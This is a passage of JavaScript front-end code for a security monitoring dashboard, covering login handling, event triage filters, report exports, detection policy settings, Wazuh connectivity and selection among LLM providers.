      switchView("events");
    }
  });

  const searchInput = document.getElementById("event-search");
  if (searchInput) {
    searchInput.addEventListener("input", () => {
      applyAllFiltersAndRedraw(true);
    });
  }
  document.getElementById("dash-search-clear")?.addEventListener("click", () => {
    const el = document.getElementById("event-search");
    if (el) el.value = "";
    applyAllFiltersAndRedraw(true);
  });
  document.getElementById("dash-search-open-all")?.addEventListener("click", () => {
    switchView("events");
  });

  document.getElementById("forensic-sev-filter").addEventListener("change", () => {
    applyAllFiltersAndRedraw(true);
  });

  document.getElementById("severity-chip")?.addEventListener("click", () => {
    const sel = document.getElementById("forensic-sev-filter");
    if (sel) sel.value = "ALL";
    applyAllFiltersAndRedraw(true);
  });

  document.getElementById("btn-refresh").addEventListener("click", async () => {
    await refreshAll();
    showToast("Data dashboard diperbarui.", "info");
  });
  document.getElementById("btn-test-tg")?.addEventListener("click", testTelegramIntegration);
  document.getElementById("btn-submit-eval").addEventListener("click", submitSimulatorPayload);

  document.getElementById("btn-reset-db").addEventListener("click", openResetModal);
  document.getElementById("btn-cancel-reset")?.addEventListener("click", closeResetModal);
  document.getElementById("btn-cancel-reset-x")?.addEventListener("click", closeResetModal);
  document.getElementById("form-reset-baseline")?.addEventListener("submit", confirmResetDatabase);
  document.getElementById("reset-scope-select")?.addEventListener("change", e => {
    e.target.dataset.touched = "1";
    updateResetModalState();
  });
  document.getElementById("reset-agent-select")?.addEventListener("change", updateResetModalState);
  document.getElementById("reset-admin-password")?.addEventListener("input", updateResetModalState);
  document.getElementById("reset-confirm-phrase")?.addEventListener("input", updateResetModalState);

  // Triage Quick Filter Buttons (Events Workspace)
  document.querySelectorAll(".triage-qbtn").forEach(btn => {
    btn.addEventListener("click", () => {
      activeTriageQuickFilter = btn.getAttribute("data-triage") || "ALL";
      document.querySelectorAll(".triage-qbtn").forEach(b => {
        b.classList.toggle("btn-primary", b.getAttribute("data-triage") === activeTriageQuickFilter);
      });
      applyAllFiltersAndRedraw(true);
    });
  });

  // Triage & Logout
  document.getElementById("btn-save-triage")?.addEventListener("click", saveAlertTriage);
  document.getElementById("btn-logout")?.addEventListener("click", handleSocLogout);
  document.getElementById("btn-logout-mobile")?.addEventListener("click", handleSocLogout);

  // Dynamic Threshold Simulator
  const thSlider = document.getElementById("threshold-slider");
  if (thSlider) {
    thSlider.addEventListener("input", updateDynamicThresholdSimulator);
  }
  document.getElementById("sim-bench-model")?.addEventListener("change", updateDynamicThresholdSimulator);
  document.querySelectorAll(".th-preset-btn").forEach(btn => {
    btn.addEventListener("click", () => {
      if (thSlider) {
        thSlider.value = btn.getAttribute("data-th");
        updateDynamicThresholdSimulator();
      }
    });
  });

  // Switcher Benchmark OS (Linux 18F / Windows 18F)
  document.querySelectorAll(".bench-os-btn").forEach(btn => {
    btn.addEventListener("click", () => {
      const osKey = btn.getAttribute("data-bench-os");
      if (!osKey || osKey === activeBenchmarkOs) return;
      activeBenchmarkOs = osKey;
      renderActiveBenchmark();
    });
  });

  // Audit Report Exports (Active 18F CSV & Print / Live DB Authenticated Export)
  document.getElementById("btn-export-test-csv")?.addEventListener("click", () => {
    exportActiveBenchmarkCsv();
  });
  document.getElementById("btn-print-test-report")?.addEventListener("click", () => {
    window.print();
  });
  document.getElementById("btn-export-live-csv")?.addEventListener("click", () => {
    downloadAuthenticatedReport("csv", "live_db");
  });
  document.getElementById("btn-print-live-report")?.addEventListener("click", () => {
    downloadAuthenticatedReport("html", "live_db");
  });
  document.getElementById("btn-open-activity-report")?.addEventListener("click", openActivityReportModal);
  document.getElementById("btn-close-act-report-x")?.addEventListener("click", closeActivityReportModal);
  document.getElementById("btn-cancel-act-report")?.addEventListener("click", closeActivityReportModal);
  document.getElementById("act-filter-agent")?.addEventListener("change", syncActivityReportFilters);
  document.querySelectorAll(".act-range-btn").forEach(btn => {
    btn.addEventListener("click", () => setActivityRangePreset(btn.getAttribute("data-act-range") || "7d"));
  });
  document.getElementById("btn-download-act-csv")?.addEventListener("click", () => {
    downloadActivityAuditReport("csv");
  });
  document.getElementById("btn-preview-act-pdf")?.addEventListener("click", () => {
    downloadActivityAuditReport("html");
  });

  const pollCheckbox = document.getElementById("toggle-poll");
  setupPollingFn = () => {
    if (pollTimer) clearInterval(pollTimer);
    if (pollCheckbox && pollCheckbox.checked && getAuthToken()) {
      const intervalMs = Math.max(5000, Number(runtimeUiPrefs.auto_refresh_ms || 15000));
      pollTimer = setInterval(refreshAll, intervalMs);
    }
  };
  pollCheckbox?.addEventListener("change", setupPollingFn);

  bindSettingsHandlers();
  bindApiKeyHandlers();
  bindResourcesHandlers();
  bindStage4bUiHandlers();

  // Toggle visibilitas password login SOC
  const socPassToggle = document.getElementById("btn-toggle-soc-pass");
  const socPassInput = document.getElementById("soc-login-pass");
  if (socPassToggle && socPassInput) {
    socPassToggle.addEventListener("click", () => {
      const showing = socPassInput.type === "text";
      socPassInput.type = showing ? "password" : "text";
      socPassToggle.setAttribute("aria-pressed", showing ? "false" : "true");
      socPassToggle.setAttribute("aria-label", showing ? "Tampilkan password" : "Sembunyikan password");
      socPassToggle.setAttribute("title", showing ? "Tampilkan password" : "Sembunyikan password");
      socPassToggle.querySelector(".eye-open")?.classList.toggle("hidden", !showing);
      socPassToggle.querySelector(".eye-closed")?.classList.toggle("hidden", showing);
    });
  }

  // Form Login SOC Dashboard
  const loginForm = document.getElementById("soc-login-form");
  if (loginForm) {
    loginForm.addEventListener("submit", async e => {
      e.preventDefault();
      const btn = document.getElementById("btn-soc-login");
      const errEl = document.getElementById("soc-login-error");
      if (errEl) errEl.classList.add("hidden");
      if (btn) {
        btn.disabled = true;
        btn.textContent = "Memverifikasi...";
      }
      try {
        const username = (document.getElementById("soc-login-user")?.value || "").trim();
        const password = document.getElementById("soc-login-pass")?.value || "";
        const res = await fetch(`${API_BASE}/auth/login`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ username, password, portal: "soc" })
        });
        const data = await res.json();
        if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);

        socJwtToken = data.access_token;
        sessionStorage.setItem("ueba_soc_jwt", socJwtToken);
        document.getElementById("soc-login-pass").value = "";
        hideSocLoginOverlay(data.user);
        showToast(`Selamat datang, ${data.user.display_name || data.user.username}.`, "success");
        await syncRuntimeSettingsSilent();
        await Promise.all([refreshAll(), fetchModelsComparison(), fetchAgentFleet(true, { silent: true })]);
        setupPollingFn();
      } catch (err) {
        if (errEl) {
          const msg = String(err?.message || err || "");
          if (msg.includes("Failed to fetch") || msg.includes("NetworkError")) {
            errEl.textContent = `Tidak dapat terhubung ke server API (${API_BASE}). Pastikan layanan backend uvicorn sedang berjalan tanpa error di server dan tunnel/jaringan aktif.`;
          } else {
            errEl.textContent = msg;
          }
          errEl.classList.remove("hidden");
        }
      } finally {
        if (btn) {
          btn.disabled = false;
          btn.textContent = "Masuk ke Dashboard";
        }
      }
    });
  }

  await fetchHealth();
  const hasSession = await restoreSocSession();
  if (hasSession) {
    await syncRuntimeSettingsSilent();
    await Promise.all([refreshAll(), fetchModelsComparison(), fetchAgentFleet(true, { silent: true })]);
    setupPollingFn();
  }
});

// ============================================================================
// 10. MODUL SISTEM 6.3: PENGATURAN SISTEM, API KEY AMAN & RESOURCE VM
// ============================================================================
let setupPollingFn = () => {};
let lastResourcesFetchAt = 0;
let pendingSvcKeyAction = null;

function applyRuntimePreferences(prefs) {
  if (!prefs || typeof prefs !== "object") return;
  runtimeUiPrefs = {
    auto_refresh_ms: Number(prefs.auto_refresh_ms || 15000),
    live_sync_interval_ms: Number(prefs.live_sync_interval_ms || 30000),
    show_seed_events: Boolean(prefs.show_seed_events === true || prefs.show_seed_events === "true")
  };
  liveSyncIntervalMs = Math.max(10000, runtimeUiPrefs.live_sync_interval_ms);
  const pollLabel = document.getElementById("toggle-poll-label");
  if (pollLabel) {
    const secs = Math.round(runtimeUiPrefs.auto_refresh_ms / 1000);
    pollLabel.textContent = `Auto-refresh ${secs} dtk`;
  }
  const topSeedChk = document.getElementById("toggle-seed-events");
  if (topSeedChk) topSeedChk.checked = runtimeUiPrefs.show_seed_events;
  const setSeedChk = document.getElementById("set-pref-seed");
  if (setSeedChk) setSeedChk.checked = runtimeUiPrefs.show_seed_events;
  setupPollingFn();
  if (currentFleetAgents.length > 0) syncAgentFilterOptions(currentFleetAgents);
}

async function syncRuntimeSettingsSilent() {
  try {
    const res = await apiFetch(`${API_BASE}/system/ui-preferences`);
    if (!res.ok) return;
    const data = await res.json();
    if (data.ui_preferences) applyRuntimePreferences(data.ui_preferences);
    const resetBtn = document.getElementById("btn-reset-db");
    if (resetBtn) {
      const blocked = data.allow_system_reset === false;
      resetBtn.disabled = blocked;
      resetBtn.classList.toggle("hidden", !isSuperAdmin());
      resetBtn.title = blocked
        ? "Dinonaktifkan di sisi server (ALLOW_SYSTEM_RESET=false)"
        : "Reset baseline terproteksi verifikasi 2 lapis (sandi admin + frasa konfirmasi)";
    }
  } catch {
    // Non-fatal saat startup
  }
}

function formatSystemEndpointError(res, data) {
  if (res && res.status === 404) {
    return `Endpoint Bagian 6.3 belum aktif di server backend (${API_BASE}). Pull pembaruan terbaru & restart uvicorn di server backend.`;
  }
  return (data && data.detail) || `HTTP ${res?.status || "?"}`;
}

let llmProviderKeys = {};

const LLM_PROVIDER_CATALOG = {
  openrouter: {
    label: "OpenRouter",
    baseUrl: "https://openrouter.ai/api/v1",
    keyEnv: "OPENROUTER_API_KEY",
    defaultModel: "openai/gpt-4o-mini",
    models: [
      { id: "openai/gpt-4o-mini", label: "GPT-4o mini (OpenRouter)" },
      { id: "openai/gpt-4.1-mini", label: "GPT-4.1 mini (OpenRouter)" },
      { id: "google/gemini-2.5-flash", label: "Gemini 2.5 Flash (OpenRouter)" },
      { id: "google/gemini-2.5-pro", label: "Gemini 2.5 Pro (OpenRouter)" },
      { id: "anthropic/claude-3.5-haiku", label: "Claude 3.5 Haiku (OpenRouter)" },
      { id: "meta-llama/llama-3.3-70b-instruct", label: "Llama 3.3 70B (OpenRouter)" }
    ]
  },
  openai: {
    label: "OpenAI",
    baseUrl: "https://api.openai.com/v1",
    keyEnv: "OPENAI_API_KEY",
    defaultModel: "gpt-4o-mini",
    models: [
      { id: "gpt-4o-mini", label: "GPT-4o mini" },
      { id: "gpt-4.1-mini", label: "GPT-4.1 mini" },
      { id: "gpt-4o", label: "GPT-4o" }
    ]
  },
  gemini: {
    label: "Gemini",
    baseUrl: "https://generativelanguage.googleapis.com/v1beta/openai",
    keyEnv: "GEMINI_API_KEY",
    defaultModel: "gemini-2.5-flash",
    models: [
      { id: "gemini-2.5-flash", label: "Gemini 2.5 Flash" },
      { id: "gemini-2.5-pro", label: "Gemini 2.5 Pro" },
      { id: "gemini-2.0-flash", label: "Gemini 2.0 Flash" }
    ]
  },
  groq: {
    label: "Groq",
    baseUrl: "https://api.groq.com/openai/v1",
    keyEnv: "GROQ_API_KEY",
    defaultModel: "llama-3.3-70b-versatile",
    models: [
      { id: "llama-3.3-70b-versatile", label: "Llama 3.3 70B Versatile" },
      { id: "llama-3.1-8b-instant", label: "Llama 3.1 8B Instant" }
    ]
  },
  ollama: {
    label: "Ollama Lokal",
    baseUrl: "http://127.0.0.1:11434/v1",
    keyEnv: "OPTIONAL_LOCAL",
    defaultModel: "llama3.2",
    models: [
      { id: "llama3.2", label: "Llama 3.2 (Lokal)" },
      { id: "qwen2.5:7b", label: "Qwen 2.5 7B (Lokal)" }
    ]
  },
  custom: {
    label: "Custom",
    baseUrl: "",
    keyEnv: "LLM_API_KEY",
    defaultModel: "",
    models: []
  }
};

function detectLlmProviderFromUrl(rawUrl) {
  const low = String(rawUrl || "").toLowerCase();
  if (low.includes("openrouter.ai")) return "openrouter";
  if (low.includes("generativelanguage.googleapis.com")) return "gemini";
  if (low.includes("api.openai.com")) return "openai";
  if (low.includes("groq.com")) return "groq";
  if (low.includes("127.0.0.1") || low.includes("localhost")) return "ollama";
  return "custom";
}

function populateLlmModelSelect(provKey, currentModel, liveModels = null) {
  const sel = document.getElementById("set-llm-model-select");
  if (!sel) return;
  const cat = LLM_PROVIDER_CATALOG[provKey] || LLM_PROVIDER_CATALOG.custom;
  const items = Array.isArray(liveModels) && liveModels.length > 0 ? liveModels : cat.models;
  sel.innerHTML = "";
  const placeholder = document.createElement("option");
  placeholder.value = "";
  placeholder.textContent = items.length > 0
    ? `-- Pilih model ${cat.label} (${items.length} tersedia) --`
    : "-- Ketik slug model manual di bawah --";
  sel.appendChild(placeholder);
  const seen = new Set();
  items.forEach(m => {
    const id = String(m.id || "").trim();
    if (!id || seen.has(id)) return;
    seen.add(id);
    const opt = document.createElement("option");
    opt.value = id;
    opt.textContent = m.label && m.label !== id ? `${m.label} · ${id}` : id;
    if (m.is_free) opt.textContent += " [FREE]";
    sel.appendChild(opt);
  });
  if (currentModel && !seen.has(currentModel)) {
    const customOpt = document.createElement("option");
    customOpt.value = currentModel;
    customOpt.textContent = `${currentModel} (aktif saat ini)`;
    sel.appendChild(customOpt);
  }
  sel.value = currentModel || "";
}

function updateLlmKeyBadge(rawUrl) {
  const badge = document.getElementById("llm-active-key-badge");
  if (!badge) return;
  const provKey = detectLlmProviderFromUrl(rawUrl);
  const cat = LLM_PROVIDER_CATALOG[provKey] || LLM_PROVIDER_CATALOG.custom;
  const pkeys = llmProviderKeys || {};
  if (provKey === "ollama") {
    badge.textContent = "Provider lokal: tidak wajib API Key (opsional via LLM_API_KEY).";
    badge.className = "text-xs text-emerald-700 font-medium";
    return;
  }
  const primarySet = Boolean(pkeys[cat.keyEnv]);
  const overrideSet = Boolean(pkeys.LLM_API_KEY);
  if (primarySet) {
    badge.textContent = `Key aktif untuk ${cat.label}: ${cat.keyEnv} (Terpasang)`;
    badge.className = "text-xs text-emerald-700 font-medium";
  } else if (overrideSet) {
    badge.textContent = `Key aktif untuk ${cat.label}: LLM_API_KEY (Override Terpasang)`;
    badge.className = "text-xs text-blue-700 font-medium";
  } else {
    badge.textContent = `Key untuk ${cat.label} (${cat.keyEnv}) belum diatur — tambahkan di Manajemen API Key.`;
    badge.className = "text-xs text-amber-700 font-medium";
  }
}

function applyLlmProviderSelection(provKey, modelOverride = null, urlOverride = null) {
  const cat = LLM_PROVIDER_CATALOG[provKey] || LLM_PROVIDER_CATALOG.custom;
  const urlEl = document.getElementById("set-llm-base-url");
  const modelEl = document.getElementById("set-llm-model");
  const provEl = document.getElementById("set-llm-provider");
  if (provEl) provEl.value = provKey;
  const nextUrl = urlOverride !== null ? urlOverride : cat.baseUrl;
  if (urlEl && nextUrl) urlEl.value = nextUrl;
  const nextModel = modelOverride !== null ? modelOverride : cat.defaultModel;
  if (modelEl && nextModel) modelEl.value = nextModel;
  populateLlmModelSelect(provKey, modelEl ? modelEl.value.trim() : nextModel);
  updateLlmKeyBadge(urlEl ? urlEl.value.trim() : nextUrl);
}

async function loadSystemSettings() {
  try {
    const res = await apiFetch(`${API_BASE}/system/settings?audit_limit=25`);
    const data = await res.json();
    if (!res.ok) throw new Error(formatSystemEndpointError(res, data));

    const locked = Boolean(data.read_only_locked);
    const appEnv = String(data.app_env || "lab").toUpperCase();
    const envBadge = document.getElementById("settings-app-env-badge");
    if (envBadge) {
      envBadge.textContent = appEnv;
      envBadge.className = appEnv === "PUBLIC" ? "sev sev-notice" : "sev sev-normal";
    }
    const lockBadge = document.getElementById("settings-lock-badge");
    if (lockBadge) lockBadge.classList.toggle("hidden", !locked);

    const resetBadge = document.getElementById("settings-reset-badge");
    if (resetBadge) {
      resetBadge.textContent = data.allow_system_reset ? "Reset: Diizinkan" : "Reset: Terkunci";
      resetBadge.className = data.allow_system_reset
        ? "sev border-slate-200 bg-white text-slate-700"
        : "sev sev-warning";
    }
    const resetBtn = document.getElementById("btn-reset-db");
    if (resetBtn) {
      const blocked = data.allow_system_reset === false;
      resetBtn.disabled = blocked;
      resetBtn.title = blocked
        ? "Dinonaktifkan di sisi server (ALLOW_SYSTEM_RESET=false)"
        : "Reset baseline terproteksi verifikasi 2 lapis (sandi admin + frasa konfirmasi)";
    }

    const rulesBadge = document.getElementById("settings-rules-version");
    if (rulesBadge && data.rules_metadata) {
      rulesBadge.textContent = `v${data.rules_metadata.version || "3.0"} · Hot-Reload Ready`;
    }

    const pol = data.operational_policies || {};
    const bh = Array.isArray(pol.business_hours_range) ? pol.business_hours_range : [8.0, 17.5];
    const setVal = (id, v) => {
      const el = document.getElementById(id);
      if (el && v !== undefined && v !== null) el.value = String(v);
    };
    setVal("set-bh-start", bh[0]);
    setVal("set-bh-end", bh[1]);
    setVal("set-high-z", pol.high_impact_z_threshold ?? 3.0);
    setVal("set-benign-max", pol.benign_guard_max_score ?? 55.0);
    setVal("set-bf-thresh", pol.failed_count_brute_force_threshold ?? 3);
    setVal("set-low-vol", pol.low_volume_event_threshold ?? 10);
    setVal("set-max-cmd", pol.max_command_line_length ?? 500);

    const conn = data.connectivity || {};
    setVal("set-wazuh-url", conn.WAZUH_API_URL || "");
    setVal("set-wazuh-user", conn.WAZUH_API_USER || "");
    setVal("set-wazuh-ssl", conn.WAZUH_VERIFY_SSL ? "true" : "false");
    setVal("set-wazuh-ts", conn.WAZUH_MANAGER_TAILSCALE_IP || "");
    setVal("set-wazuh-pub", conn.WAZUH_MANAGER_PUBLIC_HOST || "");
    setVal("set-tg-chat", conn.TELEGRAM_CHAT_ID || "");
    setVal("set-pub-api", conn.PUBLIC_API_BASE_URL || "");
    setVal("set-llm-enabled", conn.ENABLE_LLM_EXPLAINER === false ? "false" : "true");
    const llmStatus = conn.LLM_PROVIDER_STATUS || {};
    llmProviderKeys = llmStatus.provider_keys || {};
    const resolvedBaseUrl = conn.LLM_BASE_URL || llmStatus.base_url || "https://openrouter.ai/api/v1";
    const resolvedModel = conn.LLM_MODEL || llmStatus.model || "";
    setVal("set-llm-base-url", resolvedBaseUrl);
    setVal("set-llm-model", resolvedModel);
    setVal("set-llm-fallback-models", conn.LLM_FALLBACK_MODELS || "");
    const provKey = detectLlmProviderFromUrl(resolvedBaseUrl);
    setVal("set-llm-provider", provKey);
    populateLlmModelSelect(provKey, resolvedModel);
    updateLlmKeyBadge(resolvedBaseUrl);

    const prefs = data.ui_preferences || {};
    applyRuntimePreferences(prefs);
    setVal("set-pref-refresh", prefs.auto_refresh_ms || 15000);
    setVal("set-pref-livesync", prefs.live_sync_interval_ms || 30000);
    const seedChk = document.getElementById("set-pref-seed");
    if (seedChk) seedChk.checked = prefs.show_seed_events !== false;

    ["btn-save-policies", "btn-save-connectivity", "btn-save-prefs"].forEach(id => {
      const b = document.getElementById(id);
      if (b) {
        b.disabled = locked;
        b.title = locked ? "Terkunci (Read-Only) saat APP_ENV=public" : "";
      }
    });

    renderSettingsAuditLogs(data.audit_logs || []);
  } catch (err) {
    showToast(`Gagal memuat Pengaturan Sistem: ${err.message}`, "error");
  }
}

function renderSettingsAuditLogs(logs) {
  const tbody = document.getElementById("tbody-settings-audit");
  if (!tbody) return;
  if (!logs || logs.length === 0) {
    tbody.innerHTML = `<tr><td colspan="5" class="text-center text-slate-500 py-8">Belum ada riwayat perubahan pengaturan.</td></tr>`;
    return;
  }
  tbody.innerHTML = logs.map(item => `
    <tr>
      <td class="mono text-xs text-slate-500 whitespace-nowrap">${escapeHtml(formatCompactTime(item.created_at) || item.created_at || "-")}</td>
      <td class="mono text-xs font-medium text-slate-800">${escapeHtml(item.actor || "-")}</td>
      <td><span class="sev border-slate-200 bg-slate-50 text-slate-700">${escapeHtml(item.action || "-")}</span></td>
      <td class="mono text-xs text-slate-600">${escapeHtml(item.target || "-")}</td>
      <td class="text-xs text-slate-700">${escapeHtml(item.summary || "-")}</td>
    </tr>
  `).join("");
}

function bindSettingsHandlers() {
  document.getElementById("btn-reload-settings")?.addEventListener("click", () => {
    loadSystemSettings();
    showToast("Konfigurasi sistem disegarkan.", "info");
  });

  document.getElementById("form-settings-policies")?.addEventListener("submit", async e => {
    e.preventDefault();
    const btn = document.getElementById("btn-save-policies");
    if (btn) btn.disabled = true;
    try {
      const payload = {
        business_hours_range: [
          parseFloat(document.getElementById("set-bh-start")?.value || "8"),
          parseFloat(document.getElementById("set-bh-end")?.value || "17.5")
        ],
        high_impact_z_threshold: parseFloat(document.getElementById("set-high-z")?.value || "3.0"),
        benign_guard_max_score: parseFloat(document.getElementById("set-benign-max")?.value || "55.0"),
        failed_count_brute_force_threshold: parseInt(document.getElementById("set-bf-thresh")?.value || "3", 10),
        low_volume_event_threshold: parseInt(document.getElementById("set-low-vol")?.value || "10", 10),
        max_command_line_length: parseInt(document.getElementById("set-max-cmd")?.value || "500", 10)
      };
      const res = await apiFetch(`${API_BASE}/system/settings/policies`, {
        method: "PATCH",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      showToast(data.message || "Kebijakan berhasil disimpan dan di-hot-reload.", "success");
      await loadSystemSettings();
    } catch (err) {
      showToast(`Gagal menyimpan kebijakan: ${err.message}`, "error");
    } finally {
      if (btn) btn.disabled = false;
    }
  });

  document.getElementById("set-llm-provider")?.addEventListener("change", e => {
    const provKey = e.target.value || "custom";
    applyLlmProviderSelection(provKey);
    const label = (LLM_PROVIDER_CATALOG[provKey] || {}).label || provKey;
    showToast(`Provider ${label} dipilih — klik Tes Koneksi LLM atau Simpan Konektivitas.`, "info");
  });

  document.getElementById("set-llm-model-select")?.addEventListener("change", e => {
    const val = (e.target.value || "").trim();
    const modelEl = document.getElementById("set-llm-model");
    if (val && modelEl) modelEl.value = val;
  });

  document.getElementById("set-llm-base-url")?.addEventListener("input", e => {
    const urlVal = (e.target.value || "").trim();
    const provKey = detectLlmProviderFromUrl(urlVal);
    const provEl = document.getElementById("set-llm-provider");
    if (provEl && provEl.value !== provKey) {
      provEl.value = provKey;
      const curModel = (document.getElementById("set-llm-model")?.value || "").trim();
      populateLlmModelSelect(provKey, curModel);
    }
    updateLlmKeyBadge(urlVal);
  });

  document.getElementById("btn-goto-api-keys-llm")?.addEventListener("click", () => {
    document.querySelector('.nav-link[data-view="apikeys"]')?.click();
  });

  document.querySelectorAll(".llm-preset-btn").forEach(btn => {
    btn.addEventListener("click", () => {
      const urlVal = btn.getAttribute("data-llm-url") || "";
      const modelVal = btn.getAttribute("data-llm-model") || "";
      const provKey = btn.getAttribute("data-llm-provider") || detectLlmProviderFromUrl(urlVal);
      applyLlmProviderSelection(provKey, modelVal, urlVal);
      showToast(`Preset provider ${btn.textContent.trim()} dimuat (klik Simpan Konektivitas).`, "info");
    });
  });

  document.getElementById("btn-fetch-llm-models")?.addEventListener("click", async () => {
    const btn = document.getElementById("btn-fetch-llm-models");
    const urlVal = (document.getElementById("set-llm-base-url")?.value || "").trim();
    const curModel = (document.getElementById("set-llm-model")?.value || "").trim();
    const provKey = detectLlmProviderFromUrl(urlVal);
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Memuat...";
    }
    try {
      const qs = urlVal ? `?base_url=${encodeURIComponent(urlVal)}` : "";
      const res = await apiFetch(`${API_BASE}/system/settings/llm/models${qs}`);
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      if (Array.isArray(data.models) && data.models.length > 0) {
        populateLlmModelSelect(provKey, curModel, data.models);
        showToast(data.detail || `${data.models.length} model berhasil dimuat.`, "success");
      } else {
        showToast(data.detail || "Tidak ada daftar model yang dikembalikan provider.", "warning");
      }
    } catch (err) {
      showToast(`Gagal memuat daftar model: ${err.message}`, "error");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Muat Model Live";
      }
    }
  });

  document.getElementById("btn-test-llm")?.addEventListener("click", async () => {
    const btn = document.getElementById("btn-test-llm");
    const box = document.getElementById("llm-test-result");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Menguji LLM...";
    }
    try {
      const payload = {
        LLM_BASE_URL: (document.getElementById("set-llm-base-url")?.value || "").trim() || undefined,
        LLM_MODEL: (document.getElementById("set-llm-model")?.value || "").trim() || undefined,
        LLM_FALLBACK_MODELS: (document.getElementById("set-llm-fallback-models")?.value || "").trim()
      };
      const res = await apiFetch(`${API_BASE}/system/settings/llm/test`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      if (box) {
        box.classList.remove("hidden", "bg-emerald-50", "border-emerald-200", "text-emerald-800", "bg-red-50", "border-red-200", "text-red-800");
        if (data.connected) {
          box.classList.add("bg-emerald-50", "border-emerald-200", "text-emerald-800");
        } else {
          box.classList.add("bg-red-50", "border-red-200", "text-red-800");
        }
        box.textContent = data.detail || (data.connected ? "Terhubung ke LLM." : "Koneksi LLM gagal.");
      }
      showToast(data.connected ? `LLM ${data.provider_label} terhubung (${data.model_used}).` : `Uji LLM gagal: ${data.provider_label}.`, data.connected ? "success" : "error");
    } catch (err) {
      showToast(`Uji koneksi LLM gagal: ${err.message}`, "error");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Tes Koneksi LLM";
      }
    }
  });

  document.getElementById("form-settings-connectivity")?.addEventListener("submit", async e => {
    e.preventDefault();
    const btn = document.getElementById("btn-save-connectivity");
    if (btn) btn.disabled = true;
    try {
      const baseUrlVal = (document.getElementById("set-llm-base-url")?.value || "").trim();
      const provKey = detectLlmProviderFromUrl(baseUrlVal || "https://openrouter.ai/api/v1");
      const cat = LLM_PROVIDER_CATALOG[provKey] || LLM_PROVIDER_CATALOG.openrouter;
      const payload = {
        WAZUH_API_URL: (document.getElementById("set-wazuh-url")?.value || "").trim(),
        WAZUH_API_USER: (document.getElementById("set-wazuh-user")?.value || "").trim(),
        WAZUH_VERIFY_SSL: document.getElementById("set-wazuh-ssl")?.value === "true",
        WAZUH_MANAGER_TAILSCALE_IP: (document.getElementById("set-wazuh-ts")?.value || "").trim(),
        WAZUH_MANAGER_PUBLIC_HOST: (document.getElementById("set-wazuh-pub")?.value || "").trim(),
        TELEGRAM_CHAT_ID: (document.getElementById("set-tg-chat")?.value || "").trim(),
        PUBLIC_API_BASE_URL: (document.getElementById("set-pub-api")?.value || "").trim(),
        ENABLE_LLM_EXPLAINER: document.getElementById("set-llm-enabled")?.value !== "false",
        LLM_MODEL: (document.getElementById("set-llm-model")?.value || "").trim() || cat.defaultModel,
        LLM_BASE_URL: baseUrlVal || cat.baseUrl,
        LLM_FALLBACK_MODELS: (document.getElementById("set-llm-fallback-models")?.value || "").trim()
      };
      const res = await apiFetch(`${API_BASE}/system/settings/connectivity`, {
        method: "PATCH",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      showToast(data.message || "Konfigurasi konektivitas diperbarui.", "success");
      await loadSystemSettings();
    } catch (err) {
      showToast(`Gagal menyimpan konektivitas: ${err.message}`, "error");
    } finally {
      if (btn) btn.disabled = false;
    }
  });

  document.getElementById("btn-test-wazuh")?.addEventListener("click", async () => {
    const btn = document.getElementById("btn-test-wazuh");
    const box = document.getElementById("wazuh-test-result");
    if (btn) {
      btn.disabled = true;
      btn.textContent = "Menguji Koneksi...";
    }
    try {
      const res = await apiFetch(`${API_BASE}/integrations/wazuh/test`, { method: "POST" });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      if (box) {
        box.classList.remove("hidden", "bg-emerald-50", "border-emerald-200", "text-emerald-800", "bg-red-50", "border-red-200", "text-red-800");
        if (data.connected) {
          box.classList.add("bg-emerald-50", "border-emerald-200", "text-emerald-800");
        } else {
          box.classList.add("bg-red-50", "border-red-200", "text-red-800");
        }
        box.textContent = data.detail || (data.connected ? "Terhubung." : "Koneksi gagal.");
      }
      await loadSystemSettings();
    } catch (err) {
      showToast(`Uji koneksi Wazuh gagal: ${err.message}`, "error");
    } finally {
      if (btn) {
        btn.disabled = false;
        btn.textContent = "Uji Koneksi Wazuh API";
      }
    }
  });

  document.getElementById("form-settings-prefs")?.addEventListener("submit", async e => {
    e.preventDefault();
    const btn = document.getElementById("btn-save-prefs");
    if (btn) btn.disabled = true;
    try {
      const payload = {
        auto_refresh_ms: parseInt(document.getElementById("set-pref-refresh")?.value || "15000", 10),
        live_sync_interval_ms: parseInt(document.getElementById("set-pref-livesync")?.value || "30000", 10),
        show_seed_events: Boolean(document.getElementById("set-pref-seed")?.checked)
      };
      const res = await apiFetch(`${API_BASE}/system/settings/preferences`, {
        method: "PATCH",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload)
      });
      const data = await res.json();
      if (!res.ok) throw new Error(data.detail || `HTTP ${res.status}`);
      if (data.ui_preferences) {
        applyRuntimePreferences(data.ui_preferences);
        applyAllFiltersAndRedraw(true);
      }
      showToast(data.message || "Preferensi dashboard diterapkan.", "success");
      await loadSystemSettings();
    } catch (err) {
      showToast(`Gagal menyimpan preferensi: ${err.message}`, "error");
    } finally {
      if (btn) btn.disabled = false;
    }
  });
}

async function loadApiKeysInventory() {
  try {
    const res = await apiFetch(`${API_BASE}/system/api-keys`);
    const data = await res.json();
    if (!res.ok) throw new Error(formatSystemEndpointError(res, data));
    renderEnvKeysTable(data.environment_keys || [], Boolean(data.read_only_locked));
    renderServiceKeysTable(data.service_keys || []);
  } catch (err) {
    showToast(`Gagal memuat inventaris API Key: ${err.message}`, "error");
  }
}

function renderEnvKeysTable(items, readOnlyLocked) {
  const tbody = document.getElementById("tbody-env-keys");
  if (!tbody) return;
  if (!items.length) {
    tbody.innerHTML = `<tr><td colspan="5" class="text-center text-slate-500 py-8">Tidak ada data inventaris kunci.</td></tr>`;
